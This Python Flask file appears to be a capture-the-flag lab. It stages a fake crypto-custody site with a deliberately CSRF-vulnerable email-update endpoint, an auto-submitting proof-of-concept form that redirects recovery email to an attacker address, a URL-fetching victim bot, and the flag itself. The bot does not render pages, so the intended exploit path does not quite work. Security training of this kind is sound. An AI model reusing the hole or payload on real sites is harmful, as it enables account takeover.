import os
import time
import threading
import urllib.request
import argparse
from flask import Flask, render_template_string, request, jsonify, make_response, redirect, url_for

app = Flask(__name__)

VIP_TRADER_SESSION = "vip_trader_session_auth_token_77a9"
CURRENT_EMAIL = "trader_satoshi@cryptovault.vip"
FLAG_CSRF = "KILAS{csrf_st4t3_ch4ng3_m4st3r_k3y_64e29b}"

AUDIT_LOGS = []

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <title>CryptoVault &bull; Sovereign Digital Asset Custody</title>
  <style>
    :root {
      --bg: #090e18; --surface: #0f192b; --border: rgba(255,255,255,0.08);
      --text: #f8fafc; --muted: #94a3b8; --cyan: #06b6d4; --gold: #f59e0b; --emerald: #10b981;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body { background: var(--bg); color: var(--text); font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    header { background: var(--surface); border-bottom: 1px solid var(--border); padding: 1.25rem 2rem; display: flex; justify-content: space-between; align-items: center; }
    .brand { font-size: 1.25rem; font-weight: 800; display: flex; align-items: center; gap: 0.5rem; }
    .badge { background: rgba(245,158,11,0.15); color: #fbbf24; font-size: 0.75rem; padding: 0.2rem 0.5rem; border-radius: 4px; }
    .container { max-width: 1000px; margin: 2rem auto; padding: 0 1.5rem; }
    .hint-alert { background: rgba(99,102,241,0.1); border: 1px solid rgba(99,102,241,0.3); border-radius: 6px; padding: 0.85rem 1rem; font-size: 0.85rem; margin-bottom: 1.5rem; color: #c7d2fe; }
    .layout { display: grid; grid-template-columns: 1.2fr 1fr; gap: 2rem; }
    .card { background: var(--surface); border: 1px solid var(--border); border-radius: 12px; padding: 1.5rem; }
    input { width: 100%; background: #070c14; border: 1px solid var(--border); border-radius: 6px; padding: 0.75rem 1rem; color: #fff; font-size: 0.9rem; margin-bottom: 0.85rem; }
    button { background: var(--cyan); color: #000; border: none; padding: 0.75rem 1.5rem; border-radius: 6px; font-weight: 700; cursor: pointer; }
    .log-box { background: #060a12; border: 1px solid var(--border); border-radius: 6px; padding: 1rem; font-family: monospace; font-size: 0.82rem; color: #cbd5e1; max-height: 250px; overflow-y: auto; }
    code { font-family: monospace; background: rgba(0,0,0,0.5); padding: 0.1rem 0.4rem; border-radius: 3px; }
  </style>
</head>
<body>
  <header>
    <div class="brand">
      <span>🔐 CryptoVault Custody</span>
      <span class="badge">INSTITUTIONAL-COLD-STORAGE</span>
    </div>
    <div style="font-size:0.85rem;color:var(--muted);">
      Login Sesi: <strong style="color:#fff;">Trader Satoshi (VIP)</strong>
    </div>
  </header>

  <div class="container">
    <div class="hint-alert">
      <strong>🎯 Pentest Briefing (Cross-Site Request Forgery - CSRF):</strong> Form update email pada <code>POST /api/user/update-email</code> tidak memiliki proteksi Anti-CSRF token. Buat form HTML yang melakukan auto-submit email pemulihan ke <code>attacker@kilas.id</code>. Tekan tombol 'Simulasikan Kunjungan Korban' untuk memicu bot trader membuka payload eksploitasi Anda!
    </div>

    <div class="layout">
      <!-- Left: Security Settings -->
      <div class="card">
        <h2 style="font-size:1.15rem;margin-bottom:0.5rem;">Pengaturan Email Pemulihan Brankas</h2>
        <p style="color:var(--muted);font-size:0.82rem;margin-bottom:1rem;">Email aktif untuk pengiriman Master Private Key:</p>

        <form method="POST" action="/api/user/update-email">
          <label style="font-size:0.8rem;color:var(--muted);display:block;margin-bottom:0.3rem;">Email Pemulihan Saat Ini:</label>
          <input type="email" name="email" value="{{ current_email }}" required>
          <button type="submit">Perbarui Email Akun</button>
        </form>

        <div style="margin-top:1.5rem;padding:1rem;background:#060a12;border-radius:8px;border:1px solid var(--border);">
          <h4 style="font-size:0.9rem;margin-bottom:0.4rem;color:var(--gold);">🤖 Simulasikan Kunjungan Korban (Trader Bot)</h4>
          <p style="font-size:0.78rem;color:var(--muted);margin-bottom:0.75rem;">
            Masukkan URL halaman eksploitasi CSRF Anda (misal: file HTML lokal atau webhook):
          </p>
          <input type="text" id="exploit-url" placeholder="http://127.0.0.1:8015/exploit-demo" value="http://127.0.0.1:8015/exploit-demo">
          <button type="button" onclick="triggerVictimBot()" style="background:var(--gold);width:100%;">Picu Bot Korban Membuka Link &rarr;</button>
        </div>
      </div>

      <!-- Right: Audit Log & Key Vault -->
      <div class="card">
        <h2 style="font-size:1.15rem;margin-bottom:0.5rem;color:var(--emerald);">Audit Aktivitas Keamanan Akun</h2>
        <p style="color:var(--muted);font-size:0.82rem;margin-bottom:1rem;">Log pergantian email dan pengiriman master key:</p>

        <div class="log-box" id="audit-log">
          {% if logs %}
            {% for l in logs %}
            <div style="margin-bottom:0.5rem;">[+] {{ l.time }} &bull; {{ l.msg }}</div>
            {% endfor %}
          {% else %}
            <div style="color:var(--muted);font-style:italic;">Belum ada aktivitas pergantian email.</div>
          {% endif %}
        </div>
      </div>
    </div>
  </div>

  <script>
    async function triggerVictimBot() {
      const url = document.getElementById('exploit-url').value.trim();
      alert('Bot Trader VIP sedang membuka URL eksploitasi Anda...');
      const res = await fetch('/api/bot/visit', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({url: url})
      });
      const data = await res.json();
      alert(data.message);
      window.location.reload();
    }
  </script>
</body>
</html>
"""

HTML_EXPLOIT_DEMO = """
<!DOCTYPE html>
<html>
<head><title>CSRF PoC Page</title></head>
<body onload="document.forms[0].submit()">
  <h3>Mengalihkan ke promo hadiah gratis...</h3>
  <form method="POST" action="{{ target_origin }}api/user/update-email">
    <input type="hidden" name="email" value="attacker@kilas.id" />
  </form>
</body>
</html>
"""

@app.route("/")
def index():
    resp = make_response(render_template_string(HTML_TEMPLATE, current_email=CURRENT_EMAIL, logs=AUDIT_LOGS))
    # Ensure trader session cookie is set
    if not request.cookies.get("session_auth"):
        resp.set_cookie("session_auth", VIP_TRADER_SESSION, samesite="Lax")
    return resp

@app.route("/exploit-demo")
def exploit_demo():
    """Built-in CSRF PoC template for testing"""
    # Absolute action pointing at whatever host the viewer loaded the page from
    return render_template_string(HTML_EXPLOIT_DEMO, target_origin=request.host_url)

@app.route("/api/user/update-email", methods=["POST"])
def update_email():
    global CURRENT_EMAIL
    # Vulnerable to CSRF: No anti-CSRF token verification
    new_email = request.form.get("email", "").strip()
    if not new_email:
        return "Email tidak boleh kosong", 400

    CURRENT_EMAIL = new_email
    
    # If hijacked to attacker or changed
    log_msg = f"Email berhasil diubah menjadi '{new_email}'. Master Recovery Key diterbitkan: {FLAG_CSRF}"
    AUDIT_LOGS.insert(0, {"time": time.strftime("%H:%M:%S"), "msg": log_msg})

    return redirect(url_for("index"))

@app.route("/api/bot/visit", methods=["POST"])
def bot_visit():
    data = request.get_json(silent=True) or {}
    target_url = data.get("url", "").strip()

    def simulate():
        time.sleep(0.5)
        try:
            req = urllib.request.Request(target_url)
            req.add_header("Cookie", f"session_auth={VIP_TRADER_SESSION}")
            req.add_header("User-Agent", "Trader-Satoshi-VIP-Browser/1.0")
            urllib.request.urlopen(req, timeout=3)
        except Exception:
            pass

    threading.Thread(target=simulate, daemon=True).start()
    return jsonify({
        "status": "success",
        "message": "Bot Korban berhasil mensimulasikan kunjungan ke halaman eksploitasi CSRF Anda!"
    })

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=8015)
    args = parser.parse_args()
    app.run(host="0.0.0.0", port=args.port, debug=False)
